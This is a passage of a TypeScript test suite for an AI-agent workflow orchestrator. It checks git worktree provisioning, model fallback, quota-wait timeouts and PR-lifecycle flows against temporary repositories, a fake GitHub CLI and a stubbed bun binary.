      // Missing bun shim (exit 127) still rejects and rolls back even on stage: "fix".
      const brokenShimDir = path.join(tmpRoot, "broken-bin");
      fs.mkdirSync(brokenShimDir, { recursive: true });
      const brokenBun = path.join(brokenShimDir, "bun");
      fs.writeFileSync(brokenBun, "#!/bin/sh\nexit 127\n", { mode: 0o755 });
      await assert.rejects(
        () =>
          provisionWritableWorktreeAsync({
            projectPath: projectDir,
            stage: "fix",
            baseBranch: "t3/valid-pr",
            branchSlug: "pr-43-ci-1",
            env: {
              T3CODE_HOME: t3HomeDir,
              HOME: path.join(tmpRoot, "empty-home"),
              PATH: `${brokenShimDir}:${process.env.PATH ?? ""}`,
            },
          }),
        /exit 127/,
      );
      assert.equal(fs.readdirSync(path.join(worktreesRootDir, "repo")).length, 3);
    });
  });

  it("executes real worktree provisioning and cleanup effects in runAgentWithFallback across fallbacks, provisioning failures, and quota-wait timeouts", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");

    await withTempGitFixture("openbudget", async ({
      originDir,
      seedDir,
      projectDir,
      t3HomeDir,
      worktreesRootDir,
      runQuiet,
    }) => {
      await writeOfflineBunWorkspaceFixture(seedDir, runQuiet);
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "feat: valid main"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "main"]);

      // Also push a drifted-lockfile branch to test step.try terminal provisioning failure.
      runQuiet("git", ["-C", seedDir, "checkout", "-b", "broken-main"]);
      fs.writeFileSync(
        path.join(seedDir, "package.json"),
        JSON.stringify(
          {
            name: "fixture-monorepo",
            private: true,
            workspaces: ["packages/*"],
            dependencies: { "@fixture/missing": "workspace:*" },
          },
          null,
          2,
        ),
      );
      runQuiet("git", ["-C", seedDir, "add", "package.json"]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "chore: broken lock"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "broken-main"]);

      runQuiet("git", ["clone", "--single-branch", "--branch", "main", originDir, projectDir]);

      const schemaStub = createWorkflowSchemaStub();
      const g = globalThis as Record<string, unknown>;
      const previous = {
        T3: g.T3,
        Effect: g.Effect,
        Schema: g.Schema,
        Schedule: g.Schedule,
        T3CODE_HOME: process.env.T3CODE_HOME,
      };
      process.env.T3CODE_HOME = t3HomeDir;
      g.Schema = schemaStub;
      g.Schedule = { exponential: (x: string) => ({ exponential: x }) };
      g.Effect = {
        gen: (fn: () => Generator<unknown, unknown, unknown>) => ({
          [Symbol.iterator]: () => fn(),
        }),
        tryPromise: (opts: { try: () => Promise<unknown>; catch: (err: unknown) => unknown }) => ({
          [Symbol.iterator]: function* (): Generator<unknown, unknown, unknown> {
            return yield {
              __runPromise: async () => {
                try {
                  return await opts.try();
                } catch (err) {
                  throw opts.catch(err);
                }
              },
            };
          },
        }),
        fail: (err: unknown) => ({
          [Symbol.iterator]: function* () {
            throw err;
          },
        }),
      };

      try {
        const listRepoWorktreesOnDisk = () => {
          const dir = path.join(worktreesRootDir, "openbudget");
          return fs.existsSync(dir) ? fs.readdirSync(dir) : [];
        };
        const listT3Branches = () =>
          runQuiet("git", ["-C", projectDir, "branch", "--list", "t3/*"])
            .split("\n")
            .map((line) => line.replace(/^[*+]\s+/, "").trim())
            .filter((line) => line.length > 0);

        // Scenario A: Quota sleep -> primary real worktree -> primary fails -> immediate cleanup -> fallback real worktree succeeds.
        let routeQueue: Array<{
          primary: { instanceId: string; model: string } | null;
          fallback: { instanceId: string; model: string } | null;
          readings: never[];
          waitMs?: number;
        }> = [
          { primary: null, fallback: null, readings: [], waitMs: 5 * 60_000 },
          {
            primary: { instanceId: "claudeAgent", model: "claude-sonnet-5-5" },
            fallback: { instanceId: "antigravity", model: "gemini-4-carbon-high" },
            readings: [],
          },
        ];
        let agentHandler: (
          name: string,
          workspace: T3WorkflowTypes.WorkspaceStrategy | undefined,
        ) => { outcome: "done"; value: string; thread: { threadId: string } } | { outcome: "failed"; reason: string } = (
          name,
          workspace,
        ) => {
          assert.equal(workspace?.type, "existing_worktree");
          if (workspace?.type === "existing_worktree") {
            assert.equal(
              fs.existsSync(path.join(workspace.worktreePath, "node_modules", "@fixture", "core", "index.js")),
              true,
            );
          }
          return name === "implement-agent"
            ? { outcome: "failed", reason: "primary crashed" }
            : { outcome: "done", value: "ok", thread: { threadId: "t-fallback" } };
        };

        const claimed = new Set<string>();
        const events: string[] = [];
        const agentWorkspaces: T3WorkflowTypes.WorkspaceStrategy[] = [];

        g.T3 = {
          step: Object.assign(
            (name: string, _opts: unknown, effect: T3WorkflowTypes.Effect<unknown>) => {
              assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
              claimed.add(name);
              events.push(`step:${name}`);
              if (routeQueue.length > 0) {
                const nextRoute = routeQueue.shift()!;
                return {
                  [Symbol.iterator]: function* () {
                    return nextRoute;
                  },
                };
              }
              return effect;
            },
            {
              try: (name: string, _opts: unknown, effect: T3WorkflowTypes.Effect<unknown>) => {
                assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
                claimed.add(name);
                events.push(`step.try:${name}`);
                return {
                  [Symbol.iterator]: function* (): Generator<unknown, unknown, unknown> {
                    return yield {
                      __runPromise: async () => {
                        try {
                          const value = await runAsyncEffect(effect);
                          return { outcome: "done" as const, value };
                        } catch (err) {
                          return {
                            outcome: "failed" as const,
                            reason: err instanceof Error ? err.message : String(err),
                          };
                        }
                      },
                    };
                  },
                };
              },
            },
          ),
          sleep: (name: string, duration: string) => {
            assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
            claimed.add(name);
            events.push(`sleep:${name}:${duration}`);
            return {
              [Symbol.iterator]: function* () {
                return undefined;
              },
            };
          },
          agent: {
            try: (name: string, options: { workspace?: T3WorkflowTypes.WorkspaceStrategy }) => {
              assert.equal(claimed.has(name), false, `duplicate step name: ${name}`);
              claimed.add(name);
              events.push(`agent:${name}`);
              if (options.workspace) agentWorkspaces.push(options.workspace);
              const res = agentHandler(name, options.workspace);
              return {
                [Symbol.iterator]: function* () {
                  return res;
                },
              };
            },
          },
        };

        const fallbackRes = await runAsyncEffect(
          runAgentWithFallback({
            name: "implement-agent",
            tier: "standard",
            seed: "soodoh/openbudget#455",
            project: projectDir,
            brief: "implement",
            returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
            writableWorktree: {
              stage: "implement",
              baseBranch: "main",
              branchSlug: "issue-455-frozen-lockfile",
            },
          }),
        );
        assert.equal(fallbackRes.outcome, "done");
        assert.deepEqual(events, [
          "step:implement-agent-route",
          "sleep:implement-agent-quota-wait-1:5 minutes",
          "step:implement-agent-route-2",
          "step.try:implement-agent-worktree",
          "agent:implement-agent",
          "step.try:implement-agent-worktree-cleanup",
          "step.try:implement-agent-fallback-worktree",
          "agent:implement-agent-fallback",
        ]);
        // Only the winning fallback worktree & branch remain on disk; failed primary was cleaned up.
        const primaryWs = agentWorkspaces[0] as { type: "existing_worktree"; worktreePath: string; branch: string };
        const fallbackWs = agentWorkspaces[1] as { type: "existing_worktree"; worktreePath: string; branch: string };
        assert.equal(fs.existsSync(primaryWs.worktreePath), false);
        assert.equal(fs.existsSync(fallbackWs.worktreePath), true);
        assert.deepEqual(listT3Branches(), [fallbackWs.branch]);
        await removeWritableWorktreeAsync(projectDir, fallbackWs, { T3CODE_HOME: t3HomeDir });

        // Scenario B (Regression): Rate-limit failure cleans up worktree BEFORE retry waitForAvailableRoute times out via Effect.fail.
        claimed.clear();
        events.length = 0;
        agentWorkspaces.length = 0;
        routeQueue = [
          {
            primary: { instanceId: "claudeAgent", model: "claude-sonnet-5-5" },
            fallback: null,
            readings: [],
          },
          ...Array.from({ length: 200 }, () => ({
            primary: null,
            fallback: null,
            readings: [],
            waitMs: 15 * 60_000,
          })),
        ];
        agentHandler = () => ({ outcome: "failed", reason: "API Error: 429 rate limit exceeded" });

        await assert.rejects(
          () =>
            runAsyncEffect(
              runAgentWithFallback({
                name: "implement-agent",
                tier: "standard",
                seed: "soodoh/openbudget#456",
                project: projectDir,
                brief: "implement",
                returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
                writableWorktree: {
                  stage: "implement",
                  baseBranch: "main",
                  branchSlug: "issue-456-rate-limit",
                },
              }),
            ),
          /Timed out waiting for available model quota/,
        );
        assert.equal(events.includes("step.try:implement-agent-worktree-cleanup"), true);
        assert.deepEqual(listRepoWorktreesOnDisk(), []);
        assert.deepEqual(listT3Branches(), []);

        // Scenario C (Regression): Permanent provisioning failure on implement returns { outcome: "failed" } via step.try without wasting fallback.
        claimed.clear();
        events.length = 0;
        routeQueue = [
          {
            primary: { instanceId: "claudeAgent", model: "claude-sonnet-5-5" },
            fallback: { instanceId: "antigravity", model: "gemini-4-carbon-high" },
            readings: [],
          },
        ];
        const brokenImplRes = await runAsyncEffect(
          runAgentWithFallback({
            name: "implement-agent",
            tier: "standard",
            seed: "soodoh/openbudget#457",
            project: projectDir,
            brief: "implement",
            returns: schemaStub.String as unknown as T3WorkflowTypes.SchemaCodec<string>,
            writableWorktree: {
              stage: "implement",
              baseBranch: "broken-main",
              branchSlug: "issue-457-broken",
            },
          }),
        );
        assert.equal(brokenImplRes.outcome, "failed");
        if (brokenImplRes.outcome === "failed") {
          assert.match(brokenImplRes.reason, /worktree provisioning failed:.*bun install --frozen-lockfile failed/);
        }
        assert.deepEqual(events, [
          "step:implement-agent-route",
          "step.try:implement-agent-worktree",
        ]);
        assert.deepEqual(listRepoWorktreesOnDisk(), []);
        assert.deepEqual(listT3Branches(), []);
      } finally {
        if (previous.T3CODE_HOME === undefined) {
          delete process.env.T3CODE_HOME;
        } else {
          process.env.T3CODE_HOME = previous.T3CODE_HOME;
        }
        g.T3 = previous.T3;
        g.Effect = previous.Effect;
        g.Schema = previous.Schema;
        g.Schedule = previous.Schedule;
      }
    });
  });

  it("runs triage, to-tickets, implement escalation, and pr-lifecycle fix/review flows executing all real step effects", async () => {
    const fs = await import("node:fs");
    const path = await import("node:path");
    const { execFileSync } = await import("node:child_process");

    await withTempGitFixture("openbudget", async ({
      tmpRoot,
      originDir,
      seedDir,
      projectDir,
      t3HomeDir,
      worktreesRootDir,
      runQuiet,
    }) => {
      await writeOfflineBunWorkspaceFixture(seedDir, runQuiet);
      runQuiet("git", ["-C", seedDir, "add", "."]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "feat: valid main"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "main"]);

      // PR branch whose CI failed because bun.lock is drifted relative to package.json.
      runQuiet("git", ["-C", seedDir, "checkout", "-b", "t3/drifted-pr"]);
      fs.writeFileSync(
        path.join(seedDir, "package.json"),
        JSON.stringify(
          {
            name: "fixture-monorepo",
            private: true,
            workspaces: ["packages/*"],
            dependencies: { "@fixture/core": "workspace:*", "@fixture/missing": "workspace:*" },
          },
          null,
          2,
        ),
      );
      // The PR also carries a real change, so repairing the drift leaves a non-empty diff
      // instead of closing the PR as superseded.
      fs.writeFileSync(path.join(seedDir, "feature.txt"), "PR feature\n");
      runQuiet("git", ["-C", seedDir, "add", "package.json", "feature.txt"]);
      runQuiet("git", ["-C", seedDir, "commit", "-m", "chore: drifted lockfile on PR"]);
      runQuiet("git", ["-C", seedDir, "push", "-u", "origin", "t3/drifted-pr"]);
      const driftedPrSha = runQuiet("git", ["-C", seedDir, "rev-parse", "HEAD"]).trim();
      // Also expose refs/pull/500/head as a symbolic ref to refs/heads/t3/drifted-pr (just like GitHub tracks PR head pushes).
      runQuiet("git", ["-C", originDir, "symbolic-ref", "refs/pull/500/head", "refs/heads/t3/drifted-pr"]);

      runQuiet("git", ["clone", "--single-branch", "--branch", "main", originDir, projectDir]);
      runQuiet("git", ["-C", projectDir, "config", "user.name", "Test"]);
      runQuiet("git", ["-C", projectDir, "config", "user.email", "test@example.com"]);

      // Fresh ai-usage snapshot so real checkRouteForStage succeeds locally with 0 external calls.
      const snapshotPath = path.join(tmpRoot, "ai-usage.json");
      fs.writeFileSync(
        snapshotPath,
        JSON.stringify({
          generatedAt: Date.now(),
          providers: [
            { id: "anthropic", auth: "ok", usedPercent: 10 },
            { id: "antigravity", auth: "ok", usedPercent: 10 },
          ],
        }),
      );

      // Fake gh CLI boundary recording every command and reading mutable issue/PR state from tmpRoot/gh-state.json.
      const ghStatePath = path.join(tmpRoot, "gh-state.json");
      const ghLogPath = path.join(tmpRoot, "gh-log.jsonl");
      fs.writeFileSync(
        ghStatePath,
        JSON.stringify({
          issueLabels: ["needs-triage"],
          prHeadOid: driftedPrSha,
        }),
      );
      const fakeBinDir = path.join(tmpRoot, "bin");
      fs.mkdirSync(fakeBinDir, { recursive: true });
      const fakeGhPath = path.join(fakeBinDir, "gh");
      fs.writeFileSync(
        fakeGhPath,
        `#!/usr/bin/env node
const fs = require("node:fs");
const args = process.argv.slice(2);
fs.appendFileSync(${JSON.stringify(ghLogPath)}, JSON.stringify(args) + "\\n");
const state = JSON.parse(fs.readFileSync(${JSON.stringify(ghStatePath)}, "utf8"));
if (args[0] === "issue" && args[1] === "view") {
  process.stdout.write(JSON.stringify({
    number: 455,
    title: "Run bun install --frozen-lockfile",
    body: "Details",
    url: "https://github.com/soodoh/openbudget/issues/455",
    state: "OPEN",
    author: { login: "soodoh" },
    labels: state.issueLabels.map((name) => ({ name })),
    updatedAt: "2026-12-13T18:00:00Z",
    createdAt: "2026-12-13T18:00:00Z",
    comments: [],
  }));
} else if (args[0] === "api" && args[1] === "graphql") {
  process.stdout.write(JSON.stringify({ data: { repository: { issue: { blockedBy: { nodes: [] }, subIssuesSummary: { total: 0 }, parent: null } } } }));
} else if (args[0] === "pr" && args[1] === "list") {
  process.stdout.write("[]");
} else if (args[0] === "issue" && args[1] === "list") {
  process.stdout.write("[]");
} else if (args[0] === "pr" && args[1] === "view") {
  if (args.includes("--jq")) {
    process.stdout.write("OPEN\\n");
  } else {
    process.stdout.write(JSON.stringify({
      number: 500,
      title: "feat: budget",
      body: "Closes #455",
      url: "https://github.com/soodoh/openbudget/pull/500",
      state: "OPEN",
      isDraft: false,
      author: { login: "soodoh" },
      isCrossRepository: false,
      headRefName: "t3/drifted-pr",
      headRefOid: state.prHeadOid,
      baseRefName: "main",
      mergeable: "MERGEABLE",
      updatedAt: "2026-12-13T18:00:00Z",
      labels: [],
    }));
  }
} else if (args[0] === "pr" && args[1] === "checks") {
  process.stdout.write(JSON.stringify([{ name: "ci", state: "FAILURE", bucket: "fail" }]));
} else if (args[0] === "pr" && args[1] === "create") {
  process.stdout.write("https://github.com/soodoh/openbudget/pull/501\\n");
}
`,
        { mode: 0o755 },
      );

      const workflowsEntry = path.resolve(
        process.cwd(),
        "dotfiles",
        "personal",
        "t3",
        "workflows",
        "agent-workflows.ts",
      );
      const runnerPath = path.join(tmpRoot, "runner.mts");
      fs.writeFileSync(
        runnerPath,
        `import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import * as fs from "node:fs";
import * as path from "node:path";

const origSetTimeout = globalThis.setTimeout;
globalThis.setTimeout = ((fn: (...a: unknown[]) => void, ms?: number, ...args: unknown[]) =>
  origSetTimeout(fn, ms && ms >= 10_000 ? 0 : ms, ...args)) as typeof setTimeout;

const schemaStub = {
  String: { kind: "String" },
  Number: { kind: "Number" },
  Boolean: { kind: "Boolean" },
  Void: { kind: "Void" },
  Null: { kind: "Null" },
  Unknown: { kind: "Unknown" },
  Struct: (fields: unknown) => ({ kind: "Struct", fields }),
  Array: (item: unknown) => ({ kind: "Array", item }),
  Literals: (values: unknown) => ({ kind: "Literals", values }),
  NullOr: (item: unknown) => ({ kind: "NullOr", item }),
  Union: (members: unknown) => ({ kind: "Union", members }),
  optional: (item: unknown) => ({ kind: "optional", item }),
  Record: (k: unknown, v: unknown) => ({ kind: "Record", k, v }),
};

async function runEff(effect: any): Promise<any> {
  const iter = effect[Symbol.iterator]();
  let cur = iter.next();
  while (!cur.done) {
    const y = cur.value;
    if (y && typeof y === "object" && typeof y.__runPromise === "function") {
      let v: unknown;
      try { v = await y.__runPromise(); } catch (e) { cur = iter.throw(e); continue; }
      cur = iter.next(v);
    } else if (y && typeof y === "object" && typeof y[Symbol.iterator] === "function") {
      let v: unknown;
      try { v = await runEff(y); } catch (e) { cur = iter.throw(e); continue; }
      cur = iter.next(v);
    } else {
      cur = iter.next(y);
    }
  }
  return cur.value;
}

const g = globalThis as Record<string, unknown>;
g.Schema = schemaStub;
g.Option = { isNone: (o: any) => o._tag === "None", isSome: (o: any) => o._tag === "Some" };
g.Duration = {};
g.Schedule = { exponential: (x: string) => ({ exponential: x }) };
g.Effect = {
  fn: (fn: any) => (...args: any[]) => ({ [Symbol.iterator]: () => fn(...args) }),
  gen: (fn: any) => ({ [Symbol.iterator]: () => fn() }),
  try: (thunk: () => unknown) => ({ [Symbol.iterator]: function* () { return thunk(); } }),
  tryPromise: (fnOrOpts: any) => ({
    [Symbol.iterator]: function* () {
      return yield {
        __runPromise: async () => {
          if (typeof fnOrOpts === "function") return await fnOrOpts();
          try { return await fnOrOpts.try(); } catch (e) { throw fnOrOpts.catch(e); }
        },
      };
    },
  }),
  fail: (err: unknown) => ({ [Symbol.iterator]: function* () { throw err; } }),
};

const workflows = new Map<string, any>();
const launches: Array<{ name: string; workspace: any; thread: any }> = [];
const storeMap = new Map<string, unknown>();
let waitRound = 0;
let reviewCount = 0;
let activeFixWorktreePath = "";
let activeFixBranch = "";

g.T3 = {
  Tick: { kind: "Tick" },
  workflow: (name: string, _opts: unknown, body: any) => {
    const def = { name, version: 1, body };
    workflows.set(name, def);
    return def;
  },
  // Execute EVERY forwarded step effect for real — zero step-name mocks!
  step: Object.assign(
    (_name: string, _opts: unknown, effect: any) => effect,
    {
      try: (_name: string, _opts: unknown, effect: any) => ({
        [Symbol.iterator]: function* () {
          return yield {
            __runPromise: async () => {
              try { return { outcome: "done" as const, value: await runEff(effect) }; }
              catch (e: any) { return { outcome: "failed" as const, reason: e?.message ?? String(e) }; }
            },
          };
        },
      }),
    },
  ),
  agent: Object.assign(() => ({}), {
    try: (name: string, options: any) => {
      launches.push({ name, workspace: options.workspace, thread: options.thread });
      return {
        [Symbol.iterator]: function* () {
          return yield {
            __runPromise: async () => {
              if (name === "triage-agent") {
                return { outcome: "done", value: { nextRole: "ready-for-human", isSpec: false, needsStrongModel: false, blockerIssueNumbers: [], summary: "ok", runNotes: "" }, thread: { threadId: "t-triage" } };
              }
              if (name === "plan-tickets") {
                return { outcome: "done", value: { summary: "ok", tickets: [], runNotes: "" }, thread: { threadId: "t-plan" } };
              }
              if (name.startsWith("review-")) {
                reviewCount++;
                const verdict = reviewCount === 1 ? "changes" : "pass";
                return { outcome: "done", value: { verdict, summary: "rev", findings: verdict === "changes" ? ["polish"] : [], runNotes: "" }, thread: { threadId: \`t-\${name}\` } };
              }
              if (name === "fix-ci-1") {
                // Repair drifted package.json inside the real provisioned existing_worktree!
                activeFixWorktreePath = options.workspace.worktreePath;
                activeFixBranch = options.workspace.branch;
                fs.writeFileSync(
                  path.join(activeFixWorktreePath, "package.json"),
                  JSON.stringify({ name: "fixture-monorepo", private: true, workspaces: ["packages/*"], dependencies: { "@fixture/core": "workspace:*" } }, null, 2),
                );
                execFileSync("git", ["-C", activeFixWorktreePath, "add", "package.json"]);
                execFileSync("git", ["-C", activeFixWorktreePath, "commit", "-m", "fix: repair lockfile drift"]);
                const sha = execFileSync("git", ["-C", activeFixWorktreePath, "rev-parse", "HEAD"], { encoding: "utf8" }).trim();
                fs.writeFileSync(${JSON.stringify(ghStatePath)}, JSON.stringify({ issueLabels: ["ready-for-agent"], prHeadOid: sha }));
                return { outcome: "done", value: { outcome: "fixed", branch: activeFixBranch, headSha: sha, summary: "repaired", runNotes: "" }, thread: { threadId: "thread-fix-ci-1" } };
              }
              if (name === "fix-review-2") {
                fs.writeFileSync(path.join(activeFixWorktreePath, "NOTE.md"), "polished\\n");
                execFileSync("git", ["-C", activeFixWorktreePath, "add", "NOTE.md"]);
                execFileSync("git", ["-C", activeFixWorktreePath, "commit", "-m", "fix: address review"]);
                const sha = execFileSync("git", ["-C", activeFixWorktreePath, "rev-parse", "HEAD"], { encoding: "utf8" }).trim();
                fs.writeFileSync(${JSON.stringify(ghStatePath)}, JSON.stringify({ issueLabels: ["ready-for-agent"], prHeadOid: sha }));
                return { outcome: "done", value: { outcome: "fixed", branch: activeFixBranch, headSha: sha, summary: "polished", runNotes: "" }, thread: { threadId: "thread-fix-ci-1" } };
              }
              throw new Error(\`unexpected agent \${name}\`);
            },
          };
        },
      };
    },
  }),
  ask: () => ({ [Symbol.iterator]: function* () { return { _tag: "None" }; } }),
  wait: () => ({}),
  sleep: () => ({ [Symbol.iterator]: function* () { return undefined; } }),
  invoke: () => ({}),
  within: (_p: string, _o: unknown, eff: any) => eff,
  title: () => ({ [Symbol.iterator]: function* () { return undefined; } }),
  tags: () => ({ [Symbol.iterator]: function* () { return undefined; } }),
  subject: () => ({ [Symbol.iterator]: function* () { return undefined; } }),
  stop: (reason: string) => ({ [Symbol.iterator]: function* () { return { stopped: reason }; } }),
  skip: (reason: string) => ({ [Symbol.iterator]: function* () { return { skipped: reason }; } }),
  start: () => ({ [Symbol.iterator]: function* () { return { runId: "r-child" }; } }),
  runs: () => ({ [Symbol.iterator]: function* () { return []; } }),
  cancel: () => ({}),
  signal: () => ({}),
  signalAll: () => ({}),
  store: {
    entry: (key: string) => ({
      get: { [Symbol.iterator]: function* () { return storeMap.has(key) ? { _tag: "Some", value: storeMap.get(key) } : { _tag: "None" }; } },
      set: (val: unknown) => ({ [Symbol.iterator]: function* () { storeMap.set(key, val); return undefined; } }),
    }),
    entries: () => ({ [Symbol.iterator]: function* () { return []; } }),
    transaction: (e: unknown) => e,
  },
  every: (i: string) => ({ kind: "every", i }),
  daily: (t: string) => ({ kind: "daily", t }),
  webhook: (n: string) => ({ kind: "webhook", n }),
  issues: {},
  pullRequests: {
    wait: () => {
      waitRound++;
      const checks = waitRound === 1 ? "failing" : "passing";
      return {
        [Symbol.iterator]: function* () {
          return { _tag: "Some", value: { state: "open", checks, mergeability: "mergeable", url: "https://github.com/soodoh/openbudget/pull/500" } };
        },
      };
    },
    comment: () => ({ [Symbol.iterator]: function* () { return undefined; } }),
    act: () => ({ [Symbol.iterator]: function* () { return undefined; } }),
  },
};

await import(${JSON.stringify(workflowsEntry)});

const wtRepoDir = path.join(${JSON.stringify(worktreesRootDir)}, "openbudget");
const countWorktrees = () => (fs.existsSync(wtRepoDir) ? fs.readdirSync(wtRepoDir).length : 0);

// 1. Read-only triage & to-tickets create 0 writable worktrees on disk.
await runEff(workflows.get("triage").body({ repo: "soodoh/openbudget", issueNumber: 455 }, { id: "r-triage" }));
fs.writeFileSync(${JSON.stringify(ghStatePath)}, JSON.stringify({ issueLabels: ["ready-for-agent", "spec"], prHeadOid: ${JSON.stringify(driftedPrSha)} }));
await runEff(workflows.get("to-tickets").body({ repo: "soodoh/openbudget", issueNumber: 455 }, { id: "r-tickets" }));
assert.equal(countWorktrees(), 0);
assert.deepEqual(launches[0]?.workspace, { type: "worktree", baseRef: "origin/main", startFromOrigin: true });
assert.deepEqual(launches[1]?.workspace, { type: "worktree", baseRef: "origin/main", startFromOrigin: true });

// 2. pr-lifecycle on a drifted-bun.lock PR:
// - fix-ci-1 enters existing_worktree (bunInstalled: false, no deadlock!) and pushes fix
// - review-2 & review-3 use read-only { type: "worktree" } (0 extra writable worktrees)
// - fix-review-2 reuses activeThread (0 extra writable worktrees)
launches.length = 0;
const prOut = await runEff(workflows.get("pr-lifecycle").body({ repo: "soodoh/openbudget", prNumber: 500 }, { id: "r-pr" }));
assert.equal(prOut.merged, true);
assert.equal(countWorktrees(), 1);
assert.equal(launches.find((l) => l.name === "fix-ci-1")?.workspace?.type, "existing_worktree");
assert.deepEqual(launches.find((l) => l.name === "review-2")?.workspace, { type: "worktree", baseRef: "origin/main", startFromOrigin: true });
assert.equal(launches.find((l) => l.name === "fix-review-2")?.workspace, undefined);
assert.deepEqual(launches.find((l) => l.name === "fix-review-2")?.thread, { threadId: "thread-fix-ci-1" });

// 3. implement permanent provisioning failure (broken bun.lock on origin/main) escalates to ready-for-human via step.try instead of pausing!
execFileSync("git", ["-C", ${JSON.stringify(seedDir)}, "checkout", "main"]);
fs.writeFileSync(
  path.join(${JSON.stringify(seedDir)}, "package.json"),
  JSON.stringify({ name: "fixture-monorepo", private: true, workspaces: ["packages/*"], dependencies: { "@fixture/missing": "workspace:*" } }, null, 2),
);
execFileSync("git", ["-C", ${JSON.stringify(seedDir)}, "add", "package.json"]);
execFileSync("git", ["-C", ${JSON.stringify(seedDir)}, "commit", "-m", "chore: break main lockfile"]);
execFileSync("git", ["-C", ${JSON.stringify(seedDir)}, "push", "origin", "main"]);

fs.writeFileSync(${JSON.stringify(ghStatePath)}, JSON.stringify({ issueLabels: ["ready-for-agent"], prHeadOid: ${JSON.stringify(driftedPrSha)} }));
fs.writeFileSync(${JSON.stringify(ghLogPath)}, "");
launches.length = 0;
const implOut = await runEff(workflows.get("implement").body({ repo: "soodoh/openbudget", issueNumber: 455 }, { id: "r-impl-fail" }));
assert.match(String(implOut?.stopped ?? ""), /implement failed: worktree provisioning failed:/);
assert.equal(launches.length, 0);
assert.equal(countWorktrees(), 1); // broken implement worktree rolled back cleanly

const ghCalls = fs.readFileSync(${JSON.stringify(ghLogPath)}, "utf8").trim().split("\\n").map((l) => JSON.parse(l));
assert.equal(
  ghCalls.some((c: string[]) => c[0] === "issue" && c[1] === "edit" && c.includes("--add-label") && c.includes("ready-for-human")),
  true,
  "expected escalate-implement-failure to add ready-for-human label",
);
assert.equal(
  ghCalls.some((c: string[]) => c[0] === "issue" && c[1] === "comment" && c.some((arg) => arg.includes("worktree provisioning failed"))),
  true,
  "expected escalate-implement-failure to comment provisioning failure on issue",
);
`,
      );

      execFileSync(process.execPath, [runnerPath], {
        cwd: tmpRoot,
        stdio: "pipe",
        env: {
          ...process.env,
          T3_PROJECTS_DIR: tmpRoot,
          T3CODE_HOME: t3HomeDir,
          AI_USAGE_SNAPSHOT: snapshotPath,
          PATH: `${fakeBinDir}:${process.env.PATH ?? ""}`,
        },
      });
    });
  });
});
